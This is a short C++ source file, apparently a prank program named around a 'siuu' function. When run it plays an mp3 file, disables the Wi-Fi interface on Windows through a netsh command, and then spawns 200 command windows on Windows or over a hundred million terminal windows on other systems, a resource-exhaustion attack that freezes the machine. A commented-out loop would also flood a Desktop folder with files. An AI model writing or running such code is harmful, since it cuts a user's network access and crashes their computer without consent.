#include <iostream>
#include <cstdlib>
#include <string>
#include <fstream>

void siuu(){
#ifdef _WIN32
    system("start \"\" \"carre.mp3\"");
    std::string siuu = "netsh interface set interface name=\"Wi-fi\" admin=disabled";
    system(siuu.c_str());
#else
    system("xdg-open carre.mp3 &");
#endif
}

int main(){
    siuu();
#ifdef _WIN32
    for(int i = 0; i < 200; i++){
        system("start cmd.exe");
    }
#else
    for(int i = 0; i < 123456789; i++){
        system("x-terminal-emulator &");
    }
#endif
    /*for(int z = 0; z < 1234; z++){
        std::string path = "/home/parallels/Desktop/" + std::to_string(z) + ".txt";
        std::ofstream file(path);
        file.close();
    }*/
    return 0;
}